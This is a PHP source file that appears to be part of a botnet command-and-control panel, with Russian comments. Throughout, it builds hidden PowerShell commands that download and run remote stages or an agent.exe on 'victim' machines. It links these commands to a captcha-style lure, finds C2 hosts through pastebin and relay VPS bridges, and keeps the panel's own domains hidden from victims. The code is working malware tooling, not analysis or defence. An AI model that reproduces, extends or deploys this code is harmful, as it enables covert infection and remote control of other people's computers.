<?php
// bot_pool. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
function bot_reserved_paths(): array {
    return ['hex', 'security', 'dashboard', 'stats', 'p', 'b', 'l', 'cmd', 'x', 'hz', 'sz', 'ur', 'bot', 'api', 'tghook', 'i', 's', 'sync', 'ss', 'ba'];
}



function bot_path_free(PDO $pdo, string $path, string $exceptToken = ''): bool {
    $path = sanitize_stream_path($path);
    if ($path === '' || in_array(strtolower($path), bot_reserved_paths(), true)) {
        return false;
    }
    $st = $pdo->prepare("SELECT 1 FROM bots WHERE stream_path = ? AND token != ? LIMIT 1");
    $st->execute([$path, $exceptToken]);
    if ($st->fetchColumn()) {
        return false;
    }
    $st = $pdo->prepare("SELECT 1 FROM files WHERE stream_path = ? LIMIT 1");
    $st->execute([$path]);
    return !$st->fetchColumn();
}



function bot_pool_captcha_file_token(PDO $pdo, string $poolToken): string {
    $poolToken = preg_replace('/[^A-Za-z0-9]/', '', $poolToken) ?? '';
    if ($poolToken === '') {
        return '';
    }
    try {
        $st = $pdo->prepare("
            SELECT f.token
            FROM files f
            JOIN bots b ON b.tg_id = f.tg_id AND b.token = ?
            WHERE COALESCE(f.bot_mode, 0) = 1
              AND COALESCE(f.stream_enabled, 1) = 1
            ORDER BY f.token DESC
            LIMIT 1
        ");
        $st->execute([$poolToken]);
        return preg_replace('/[^A-Za-z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
    } catch (Throwable $e) {
        return '';
    }
}



function bot_mint_launch_command(PDO $pdo, string $token, string $streamPath): string {
    static $busy = [];
    if ($token !== '' && isset($busy[$token])) {
        return '';
    }
    if ($token !== '') {
        $busy[$token] = true;
    }
    try {
        return bot_mint_launch_command_run($pdo, $token, $streamPath);
    } finally {
        unset($busy[$token]);
    }
}

function bot_mint_launch_command_run(PDO $pdo, string $token, string $streamPath): string {
    $once = launch_once_mint($pdo, $token);
    $path = sanitize_stream_path($streamPath);
    if ($path === '') {
        return '';
    }
    if (!function_exists('bot_agent_is_built')) {
        require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    }
    if (bot_agent_is_built($token)) {
        $fileTok = bot_pool_captcha_file_token($pdo, $token);
        if ($fileTok !== '') {
            $cmd = template_command_for_token($pdo, $fileTok, build_payload_url());
            if ($cmd !== '') {
                db_retry(function () use ($pdo, $cmd, $token) {
                    $pdo->prepare("UPDATE bots SET launch_command = ? WHERE token = ?")->execute([$cmd, $token]);
                }, 'bot_launch_cmd');
                return $cmd;
            }
        }
    }
    if (!function_exists('ps_rand_ident')) {
        require_once CFMD_APP . '/engine.php';
    }
    $discRow = ['stream_path' => $path, 'discovery_paste_url' => '', 'discovery_proxy_ips' => '[]', 'bridge_host' => '', 'bridge_scheme' => ''];
    try {
        $ds = $pdo->prepare("SELECT discovery_paste_url, discovery_proxy_ips, bridge_host, bridge_scheme FROM bots WHERE token = ? LIMIT 1");
        $ds->execute([$token]);
        $dr = $ds->fetch(PDO::FETCH_ASSOC);
        if ($dr) {
            $discRow['discovery_paste_url'] = (string)($dr['discovery_paste_url'] ?? '');
            $discRow['discovery_proxy_ips'] = (string)($dr['discovery_proxy_ips'] ?? '[]');
            $discRow['bridge_host'] = (string)($dr['bridge_host'] ?? '');
            $discRow['bridge_scheme'] = (string)($dr['bridge_scheme'] ?? '');
        }
    } catch (Throwable $e) { cfmd_log('bot', 'discovery row fetch failed', $e); }
    $hosts = bot_victim_hosts($pdo, $discRow);
    $h0 = (string)($hosts[0] ?? '');
    if ($h0 === '') {
        return '';
    }
    $paste = normalize_pastebin_raw_url((string)($discRow['discovery_paste_url'] ?? ''));
    $discoveryUrl = bot_discovery_url_for_pool($pdo, $discRow);
    $proto = bot_host_scheme($discRow, $h0) . '://';
    $stageFallback = build_bot_hex_url($proto, $h0, $path, $once);
    // С VPS команда всегда на его IP. Pastebin мог держать старый URL панели — бот туда не пускаем.
    if (bot_pool_vps_host($discRow) !== '') {
        $inner = bot_inner_irm_command($stageFallback);
    } elseif ($paste !== '' && $discoveryUrl !== '') {
        $inner = bot_inner_irm_from_discovery($discoveryUrl, $stageFallback, $once);
    } else {
        $inner = bot_inner_irm_command($stageFallback);
    }
    $cmd = bot_wrap_hidden_ps($inner);
    db_retry(function () use ($pdo, $cmd, $token) {
        $pdo->prepare("UPDATE bots SET launch_command = ? WHERE token = ?")->execute([$cmd, $token]);
    }, 'bot_launch_cmd');
    return $cmd;
}



/** Launch: скачать native agent.exe и запустить скрыто (если билд есть). */
function bot_mint_launch_command_exe(PDO $pdo, string $token, string $streamPath, string $once = ''): string {
    if (!function_exists('build_bot_agent_exe_url')) {
        require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    }
    if (!function_exists('ps_rand_ident')) {
        require_once CFMD_APP . '/engine.php';
    }
    $path = sanitize_stream_path($streamPath);
    if ($path === '') {
        return '';
    }
    if ($once === '') {
        $once = launch_once_mint($pdo, $token);
    }
    $discRow = ['stream_path' => $path, 'discovery_paste_url' => '', 'discovery_proxy_ips' => '[]', 'bridge_host' => '', 'bridge_scheme' => ''];
    try {
        $ds = $pdo->prepare("SELECT discovery_paste_url, discovery_proxy_ips, bridge_host, bridge_scheme FROM bots WHERE token = ? LIMIT 1");
        $ds->execute([$token]);
        $dr = $ds->fetch(PDO::FETCH_ASSOC);
        if ($dr) {
            $discRow['discovery_paste_url'] = (string)($dr['discovery_paste_url'] ?? '');
            $discRow['discovery_proxy_ips'] = (string)($dr['discovery_proxy_ips'] ?? '[]');
            $discRow['bridge_host'] = (string)($dr['bridge_host'] ?? '');
            $discRow['bridge_scheme'] = (string)($dr['bridge_scheme'] ?? '');
        }
    } catch (Throwable $e) { cfmd_log('bot', 'discovery row fetch failed', $e); }
    $hosts = bot_victim_hosts($pdo, $discRow);
    $h0 = (string)($hosts[0] ?? '');
    if ($h0 === '') {
        return '';
    }
    $paste = normalize_pastebin_raw_url((string)($discRow['discovery_paste_url'] ?? ''));
    $discoveryUrl = bot_discovery_url_for_pool($pdo, $discRow);
    $proto = bot_host_scheme($discRow, $h0) . '://';
    $agentFallback = build_bot_agent_exe_url($proto, $h0, $path, $once);
    if (bot_pool_vps_host($discRow) !== '') {
        $inner = bot_inner_agent_download_command($agentFallback, $once);
    } elseif ($paste !== '' && $discoveryUrl !== '') {
        $inner = bot_inner_irm_agent_from_discovery($discoveryUrl, $agentFallback, $once);
    } else {
        $inner = bot_inner_agent_download_command($agentFallback, $once);
    }
    return bot_wrap_hidden_ps($inner);
}



function bot_has_live_once(PDO $pdo, string $token): bool {
    return bot_live_once_for_token($pdo, $token) !== '';
}



function bot_live_once_for_token(PDO $pdo, string $token): string {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
    if ($token === '') {
        return '';
    }
    try {
        $st = $pdo->prepare("
            SELECT nonce FROM launch_onces
            WHERE token = ? AND used_at IS NULL AND created_at > datetime('now','-6 hours')
            ORDER BY created_at DESC LIMIT 1
        ");
        $st->execute([$token]);
        $o = preg_replace('/[^a-zA-Z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
        return $o;
    } catch (Throwable $e) {
        return '';
    }
}



function bot_random_path(PDO $pdo): string {
    $chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    for ($i = 0; $i < 12; $i++) {
        $path = '';
        for ($j = 0; $j < 10; $j++) {
            $path .= $chars[random_int(0, strlen($chars) - 1)];
        }
        if (bot_path_free($pdo, $path)) {
            return $path;
        }
    }
    return '';
}



function bot_ensure_pool(PDO $pdo, int $tg_id): ?array {
    static $busy = [];
    if ($tg_id <= 0) {
        return null;
    }
    if (!empty($busy[$tg_id])) {
        $st = $pdo->prepare("SELECT * FROM bots WHERE tg_id = ? ORDER BY created_at ASC LIMIT 1");
        $st->execute([$tg_id]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        return $row ?: null;
    }
    $busy[$tg_id] = true;
    try {
        return bot_ensure_pool_run($pdo, $tg_id);
    } finally {
        unset($busy[$tg_id]);
    }
}

function bot_ensure_pool_run(PDO $pdo, int $tg_id): ?array {
    $st = $pdo->prepare("SELECT * FROM bots WHERE tg_id = ? ORDER BY created_at ASC LIMIT 1");
    $st->execute([$tg_id]);
    $row = $st->fetch(PDO::FETCH_ASSOC);
    if ($row) {
        $token = (string)($row['token'] ?? '');
        $path = sanitize_stream_path((string)($row['stream_path'] ?? ''));
        $lc = (string)($row['launch_command'] ?? '');
        $legacy = $lc !== '' && (
            strpos($lc, '-enc ') !== false
            || strpos($lc, '-match ^') !== false
            || strpos($lc, '-join[char') !== false
        );
        $needMint = $token !== '' && $path !== '' && ($lc === '' || $legacy);
        if ($needMint) {
            $row['launch_command'] = bot_mint_launch_command($pdo, $token, $path);
        }
        return $row;
    }
    $path = bot_random_path($pdo);
    if ($path === '') {
        return null;
    }
    $token = bin2hex(random_bytes(20));
    $pdo->prepare("INSERT INTO bots (token, tg_id, stream_path, label, raw_command, launch_command, enabled) VALUES (?,?,?,?,?,?,1)")
        ->execute([$token, $tg_id, $path, 'pool', '', '']);
    $cmd = bot_mint_launch_command($pdo, $token, $path);
    $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $row = $st->fetch(PDO::FETCH_ASSOC) ?: [
        'token' => $token,
        'tg_id' => $tg_id,
        'stream_path' => $path,
        'label' => 'pool',
        'launch_command' => $cmd,
        'enabled' => 1,
    ];
    $row['launch_command'] = $cmd;
    return $row;
}



function bot_parse_discovery_proxy_ips(?string $raw): array {
    $raw = trim((string)$raw);
    if ($raw === '' || $raw === '[]') {
        return [];
    }
    $decoded = json_decode($raw, true);
    $list = is_array($decoded) ? $decoded : (preg_split('/[\s,;|]+/', $raw) ?: []);
    $out = [];
    foreach ($list as $ip) {
        $ip = trim((string)$ip);
        if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
            $out[] = $ip;
        }
    }
    return array_values(array_unique($out));
}



function bot_encode_discovery_proxy_ips(array $ips): string {
    $out = [];
    foreach ($ips as $ip) {
        $ip = trim((string)$ip);
        if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
            $out[] = $ip;
        }
    }
    return json_encode(array_values(array_unique($out)), JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
}



function bot_parse_discovery_text(string $text): array {
    $sync = [];
    $proxy = [];
    $paste = '';
    foreach (preg_split('/\r\n|\n|\r/', $text) ?: [] as $line) {
        $line = trim((string)$line);
        if ($line === '' || str_starts_with($line, '#')) {
            continue;
        }
        if (stripos($line, 'sync:') === 0) {
            $u = trim(substr($line, 5));
            if ($u !== '') {
                $sync[] = $u;
            }
            continue;
        }
        if (stripos($line, 'proxy:') === 0) {
            $ip = trim(substr($line, 6));
            if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
                $proxy[] = $ip;
            }
            continue;
        }
        if (stripos($line, 'paste:') === 0) {
            $paste = normalize_pastebin_raw_url(trim(substr($line, 6)));
            continue;
        }
        if (stripos($line, 'stage:') === 0) {
            $u = trim(substr($line, 6));
            if ($u !== '') {
                $sync[] = $u;
            }
            continue;
        }
        if (preg_match('#^https?://#i', $line) && preg_match('#/bot/[a-zA-Z0-9_-]+/s/?$#', $line)) {
            $sync[] = rtrim($line, '/');
            if (!str_ends_with($sync[array_key_last($sync)], '/s')) {
                $sync[array_key_last($sync)] .= '/s';
            }
        }
    }
    return [
        'sync'  => array_values(array_unique($sync)),
        'proxy' => array_values(array_unique($proxy)),
        'paste' => $paste,
    ];
}



function bot_victim_scheme(array $pool): string {
    $s = strtolower(trim((string)($pool['bridge_scheme'] ?? '')));
    if ($s === 'https' || $s === 'http') {
        return $s;
    }
    $h = panel_domain_normalize((string)($pool['bridge_host'] ?? ''));
    if ($h !== '' && filter_var($h, FILTER_VALIDATE_IP)) {
        return 'http';
    }
    return 'http';
}



function bot_host_scheme(array $pool, string $host): string {
    $host = panel_domain_normalize($host);
    if ($host !== '' && filter_var($host, FILTER_VALIDATE_IP)) {
        $s = strtolower(trim((string)($pool['bridge_scheme'] ?? '')));
        return $s === 'https' ? 'https' : 'http';
    }
    $bridge = panel_domain_normalize((string)($pool['bridge_host'] ?? ''));
    if ($bridge !== '' && $host !== '' && strcasecmp($host, $bridge) === 0) {
        return bot_victim_scheme($pool);
    }
    return bot_victim_scheme($pool);
}



function bot_allow_panel_c2(): bool {
    $req = (string)($_SERVER['HTTP_HOST'] ?? '');
    return $req !== '' && bot_is_loopback_host($req);
}



function bot_pool_vps_host(array $pool): string {
    return panel_domain_normalize((string)($pool['bridge_host'] ?? ''));
}



/** Hosts that victims/agents may see. After VPS claim — only that VPS, never the panel. */
function bot_victim_hosts(PDO $pdo, array $pool): array {
    $bh = bot_pool_vps_host($pool);
    if ($bh !== '') {
        if (bot_host_is_panel_owned($pdo, $bh)) {
            return [];
        }
        return [$bh];
    }
    if (bot_allow_panel_c2()) {
        $out = [];
        foreach (bot_stage_hosts($pdo) as $h) {
            $h = panel_domain_normalize((string)$h);
            if ($h !== '' && !in_array($h, $out, true)) {
                $out[] = $h;
            }
        }
        return $out;
    }
    return [];
}



/** Домен kind=bridge — единственный публичный хост для install.sh / nginx upstream. Не dashboard и не payload. */
function bot_c2_public_host(PDO $pdo): string {
    $bridge = panel_bridge_host($pdo);
    if ($bridge !== '') {
        return $bridge;
    }
    $req = panel_domain_normalize((string)($_SERVER['HTTP_HOST'] ?? ''));
    if ($req !== '' && bot_is_loopback_host($req)) {
        return $req;
    }
    return '';
}



function bot_c2_fetch_host(PDO $pdo): string {
    return bot_c2_public_host($pdo);
}



function bot_c2_public_base(PDO $pdo): string {
    $h = bot_c2_public_host($pdo);
    if ($h === '') {
        return '';
    }
    return request_scheme() . '://' . $h;
}



function bot_pool_ensure_bridge_claim(PDO $pdo, array &$pool): string {
    $tok = preg_replace('/[^a-fA-F0-9]/', '', (string)($pool['bridge_claim'] ?? '')) ?? '';
    if (strlen($tok) >= 32) {
        return $tok;
    }
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)($pool['token'] ?? '')) ?? '';
    if ($poolTok === '') {
        return '';
    }
    $tok = bin2hex(random_bytes(16));
    try {
        $pdo->prepare("UPDATE bots SET bridge_claim = ? WHERE token = ?")->execute([$tok, $poolTok]);
        $pool['bridge_claim'] = $tok;
    } catch (Throwable $e) {
        cfmd_log('bot', 'bridge_claim mint failed', $e);
        return '';
    }
    return $tok;
}



function bot_render_bridge_install_script(PDO $pdo, array $pool): string {
    $srcPath = CFMD_ROOT . DIRECTORY_SEPARATOR . 'deploy' . DIRECTORY_SEPARATOR . 'install-bot-bridge.sh';
    $src = is_file($srcPath) ? (string)file_get_contents($srcPath) : '';
    if ($src === '') {
        return "#!/bin/bash\necho 'install script missing' >&2\nexit 1\n";
    }
    $body = preg_replace('/^#![^\n]*\n/', '', $src, 1) ?? $src;
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    $upstream = bot_c2_public_base($pdo);
    if ($path === '' || $upstream === '') {
        return "#!/bin/bash\necho 'bridge domain is not configured' >&2\nexit 1\n";
    }
    $claim = bot_pool_ensure_bridge_claim($pdo, $pool);
    $claimUrl = $upstream . '/bot/' . $path . '/bridge-claim?k=' . $claim;
    $cmd = "#!/bin/bash\n# cfmd bot self-host — do not share this command\n"
        . 'set -- --upstream ' . bot_posix_shell_arg($upstream)
        . ' --path ' . bot_posix_shell_arg($path)
        . ' --claim-url ' . bot_posix_shell_arg($claimUrl)
        . ' --claim-token ' . bot_posix_shell_arg($claim);
    return $cmd . " \"\$@\"\n" . $body;
}



function bot_bridge_claim_apply(PDO $pdo, array $pool, string $ip, string $host, string $base): array {
    $ip = trim($ip);
    if ($ip === '' || !filter_var($ip, FILTER_VALIDATE_IP)) {
        return ['ok' => 0, 'error' => 'bad_ip'];
    }
    $host = panel_domain_normalize($host !== '' ? $host : $ip);
    if ($host === '') {
        $host = $ip;
    }
    $scheme = 'http';
    if (preg_match('#^https://#i', $base)) {
        $scheme = 'https';
    } elseif (preg_match('#^http://#i', $base)) {
        $scheme = 'http';
    }
    $ips = bot_parse_discovery_proxy_ips($pool['discovery_proxy_ips'] ?? '[]');
    if (!in_array($ip, $ips, true)) {
        $ips[] = $ip;
    }
    $enc = bot_encode_discovery_proxy_ips($ips);
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($pool['token'] ?? '')) ?? '';
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    if ($token === '') {
        return ['ok' => 0, 'error' => 'bad_pool'];
    }
    if (bot_host_is_panel_owned($pdo, $host) || bot_ip_is_panel_owned($pdo, $ip)) {
        return ['ok' => 0, 'error' => 'our_host'];
    }
    $pdo->prepare("UPDATE bots SET discovery_proxy_ips = ?, bridge_host = ?, bridge_scheme = ? WHERE token = ?")
        ->execute([$enc, $host, $scheme, $token]);
    if (function_exists('known_user_bridge_ips_invalidate')) {
        known_user_bridge_ips_invalidate();
    }
    $cmd = $path !== '' ? bot_mint_launch_command($pdo, $token, $path) : '';
    return [
        'ok' => 1,
        'ip' => $ip,
        'host' => $host,
        'scheme' => $scheme,
        'sync' => rtrim($scheme . '://' . $host, '/') . '/bot/' . $path . '/s',
        'launch_command' => $cmd,
    ];
}



function bot_c2_pick_hosts(PDO $pdo, array $pool): array {
    $out = [];
    $add = static function (string $h) use (&$out, $pdo): void {
        $h = panel_domain_normalize($h);
        if ($h === '' || in_array($h, $out, true)) {
            return;
        }
        if (bot_host_is_panel_owned($pdo, $h)) {
            return;
        }
        $out[] = $h;
    };
    $add((string)($pool['bridge_host'] ?? ''));
    foreach (bot_parse_discovery_proxy_ips($pool['discovery_proxy_ips'] ?? '[]') as $ip) {
        $add((string)$ip);
    }
    foreach (bot_victim_hosts($pdo, $pool) as $h) {
        $add((string)$h);
    }
    return $out;
}



function bot_sync_url_for_host(array $pool, string $host): string {
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    $host = panel_domain_normalize($host);
    if ($path === '' || $host === '') {
        return '';
    }
    return rtrim(bot_host_scheme($pool, $host) . '://' . $host, '/') . '/bot/' . $path . '/s';
}



function bot_sync_urls_for_pool(PDO $pdo, array $pool): array {
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    if ($path === '') {
        return [];
    }
    $out = [];
    foreach (bot_victim_hosts($pdo, $pool) as $h) {
        $u = rtrim(bot_host_scheme($pool, $h) . '://' . $h, '/') . '/bot/' . $path . '/s';
        if (!in_array($u, $out, true)) {
            $out[] = $u;
        }
    }
    return $out;
}



function bot_bridge_urls_for_pool(PDO $pdo, array $pool): array {
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    if ($path === '') {
        return [];
    }
    $out = [];
    foreach (bot_victim_hosts($pdo, $pool) as $h) {
        $u = rtrim(bot_host_scheme($pool, $h) . '://' . $h, '/') . '/bot/' . $path . '/bridge.txt';
        if (!in_array($u, $out, true)) {
            $out[] = $u;
        }
    }
    return $out;
}



function bot_pool_discovery_meta(PDO $pdo, array $pool, string $token = ''): array {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token !== '' ? $token : (string)($pool['token'] ?? '')) ?? '';
    $once = $token !== '' ? bot_live_once_for_token($pdo, $token) : '';
    $paste = normalize_pastebin_raw_url((string)($pool['discovery_paste_url'] ?? ''));
    $proxies = bot_parse_discovery_proxy_ips($pool['discovery_proxy_ips'] ?? '[]');
    $bridgeHost = panel_domain_normalize((string)($pool['bridge_host'] ?? ''));
    bot_pool_ensure_bridge_claim($pdo, $pool);
    return [
        'discovery_paste_url' => $paste,
        'discovery_proxy_ips' => $proxies,
        'discovery_url' => bot_discovery_url_for_pool($pdo, $pool),
        'bridge_urls' => bot_bridge_urls_for_pool($pdo, $pool),
        'c2_hosts' => bot_c2_pick_hosts($pdo, $pool),
        'bridge_host' => $bridgeHost,
        'bridge_scheme' => $bridgeHost !== '' ? bot_victim_scheme($pool) : '',
        'discovery_text' => build_bot_discovery_text($pdo, $pool, $once),
        'sync_urls' => bot_sync_urls_for_pool($pdo, $pool),
        'needs_vps' => ($bridgeHost === '' && !bot_allow_panel_c2()) ? 1 : 0,
        'install' => bot_bridge_install_cmd($pdo, $pool),
    ];
}



function bot_bridge_install_cmd(PDO $pdo, array $pool): array {
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    $req = panel_domain_normalize((string)($_SERVER['HTTP_HOST'] ?? ''));
    $empty = [
        'upstream' => '',
        'pool_path' => $path,
        'install_curl' => '',
        'install_local' => '',
        'script_path' => 'deploy/install-bot-bridge.sh',
        'loopback' => $req !== '' && bot_is_loopback_host($req) ? 1 : 0,
        'missing_bridge' => 0,
    ];
    if ($path === '') {
        return $empty;
    }
    $host = bot_c2_public_host($pdo);
    if ($host === '') {
        $empty['missing_bridge'] = 1;
        return $empty;
    }
    $claim = bot_pool_ensure_bridge_claim($pdo, $pool);
    $scheme = request_scheme();
    $upstream = $scheme . '://' . $host;
    $installUrl = $upstream . '/bot/' . $path . '/install.sh?k=' . $claim;
    $args = '--upstream ' . bot_posix_shell_arg($upstream) . ' --path ' . bot_posix_shell_arg($path);
    return [
        'upstream' => $upstream,
        'pool_path' => $path,
        'install_curl' => linux_fetch_pipe_bash($installUrl),
        'install_local' => 'sudo bash install-bot-bridge.sh ' . $args,
        'script_path' => 'deploy/install-bot-bridge.sh',
        'loopback' => bot_is_loopback_host($host) ? 1 : 0,
        'missing_bridge' => 0,
    ];
}



function bot_bridge_public_url(string $streamPath, string $host = ''): string {
    $path = sanitize_stream_path($streamPath);
    if ($path === '') {
        return '';
    }
    $host = panel_domain_normalize($host !== '' ? $host : (string)($_SERVER['HTTP_HOST'] ?? 'localhost'));
    if ($host === '') {
        return '';
    }
    return request_scheme() . '://' . $host . '/bot/' . $path . '/bridge.txt';
}



function bot_discovery_url_for_pool(PDO $pdo, array $pool): string {
    if (bot_pool_vps_host($pool) !== '') {
        $urls = bot_bridge_urls_for_pool($pdo, $pool);
        return $urls[0] ?? '';
    }
    $paste = normalize_pastebin_raw_url((string)($pool['discovery_paste_url'] ?? ''));
    if ($paste !== '') {
        return $paste;
    }
    $urls = bot_bridge_urls_for_pool($pdo, $pool);
    return $urls[0] ?? '';
}



function bot_is_loopback_host(string $host): bool {
    $h = strtolower(trim(explode(':', $host, 2)[0]));
    return in_array($h, ['localhost', '127.0.0.1', '::1'], true);
}



function bot_is_loopback_addr(string $ip): bool {
    $ip = trim($ip);
    return $ip === '127.0.0.1' || $ip === '::1' || $ip === '::ffff:127.0.0.1';
}



/** Локальный php -S: не уводим stage/sync на боевые payload-домены. */
function bot_stage_hosts(PDO $pdo): array {
    $req = trim((string)($_SERVER['HTTP_HOST'] ?? ''));
    if ($req !== '' && bot_is_loopback_host($req)) {
        return [$req];
    }
    $hosts = panel_payload_hosts($pdo);
    if ($hosts) {
        return $hosts;
    }
    $fb = panel_domain_normalize($req !== '' ? $req : 'localhost');
    return $fb !== '' ? [$fb] : ['localhost'];
}



function bot_normalize_ip(string $ip): string {
    $ip = strtolower(trim($ip));
    if ($ip === '') {
        return '';
    }
    if (str_starts_with($ip, '::ffff:')) {
        $ip = substr($ip, 7);
    }
    return filter_var($ip, FILTER_VALIDATE_IP) ? $ip : '';
}



/** IPs that are the VPS/edge, never the victim machine. */
function bot_bridge_skip_ips(array $pool): array {
    $skip = [];
    $add = static function (string $raw) use (&$skip): void {
        $ip = bot_normalize_ip($raw);
        if ($ip !== '') {
            $skip[$ip] = true;
        }
    };
    foreach (bot_parse_discovery_proxy_ips($pool['discovery_proxy_ips'] ?? '[]') as $ip) {
        $add((string)$ip);
    }
    $add((string)($pool['bridge_host'] ?? ''));
    $add(get_direct_remote_addr());
    $peer = bot_normalize_ip(get_direct_remote_addr());
    if (cfmd_ip_is_cloudflare($peer)) {
        $add((string)($_SERVER['HTTP_CF_CONNECTING_IP'] ?? ''));
        $add((string)($_SERVER['HTTP_TRUE_CLIENT_IP'] ?? ''));
    }
    return $skip;
}



function bot_bridge_token_ok(array $pool): bool {
    $want = preg_replace('/[^a-fA-F0-9]/', '', (string)($pool['bridge_claim'] ?? '')) ?? '';
    $got = preg_replace('/[^a-fA-F0-9]/', '', (string)($_SERVER['HTTP_X_CFMD_BRIDGE'] ?? '')) ?? '';
    return $want !== '' && $got !== '' && strlen($got) === strlen($want) && hash_equals($want, $got);
}



function bot_sync_enforce_proxy(PDO $pdo, array $pool): void {
    $remote = bot_normalize_ip(get_direct_remote_addr());
    if ($remote === '' || bot_is_loopback_addr($remote) || bot_is_loopback_addr(get_direct_remote_addr())) {
        return;
    }
    $vps = bot_pool_vps_host($pool);
    if ($vps === '' || bot_host_is_panel_owned($pdo, $vps)) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        header('Cache-Control: no-store');
        echo 'gone';
        exit;
    }
    if (bot_bridge_token_ok($pool)) {
        return;
    }
    $allowed = bot_parse_discovery_proxy_ips($pool['discovery_proxy_ips'] ?? '[]');
    $bh = bot_pool_vps_host($pool);
    $bhIp = bot_normalize_ip($bh);
    if ($bhIp !== '') {
        $allowed[] = $bhIp;
    }
    if (!$allowed) {
        $allowed = dash_proxy_ips();
    }
    $allowed = array_values(array_unique(array_filter(array_map('bot_normalize_ip', $allowed))));
    if (!$allowed) {
        http_response_code(404);
        header('Content-Type: text/plain; charset=UTF-8');
        header('Cache-Control: no-store');
        echo 'gone';
        exit;
    }
    foreach (bot_request_edge_ips() as $ip) {
        foreach ($allowed as $ok) {
            if ($ok !== '' && hash_equals($ok, $ip)) {
                return;
            }
        }
    }
    http_response_code(403);
    header('Content-Type: text/plain; charset=UTF-8');
    header('Cache-Control: no-store');
    echo 'denied';
    exit;
}



function bot_sync_url(string $streamPath, ?PDO $pdo = null, array $pool = []): string {
    $id = sanitize_stream_path($streamPath);
    if ($id === '') {
        return '';
    }
    if ($pdo && $pool) {
        $urls = bot_sync_urls_for_pool($pdo, $pool);
        if ($urls) {
            return $urls[0];
        }
    }
    if (!bot_allow_panel_c2()) {
        return '';
    }
    $proto = request_scheme() . '://';
    $host = (string)($_SERVER['HTTP_HOST'] ?? 'localhost');
    return rtrim($proto . $host, '/') . '/bot/' . $id . '/s';
}



function bot_host_is_panel_owned(PDO $pdo, string $host): bool {
    $host = panel_domain_normalize($host);
    if ($host === '') {
        return true;
    }
    if (bot_is_loopback_host($host)) {
        return false;
    }
    $kind = panel_host_kind($pdo, $host);
    if (in_array($kind, ['admin', 'payload', 'embed', 'bridge'], true)) {
        return true;
    }
    foreach (panel_owned_hosts($pdo) as $h) {
        if ($h === $host) {
            return true;
        }
    }
    return false;
}



/** install.sh / bridge-claim — только домен kind=bridge (или localhost). */
function bot_host_allows_bridge_setup(PDO $pdo): bool {
    $host = panel_request_host();
    if (bot_is_loopback_host($host)) {
        return true;
    }
    return panel_host_kind($pdo, $host) === 'bridge';
}
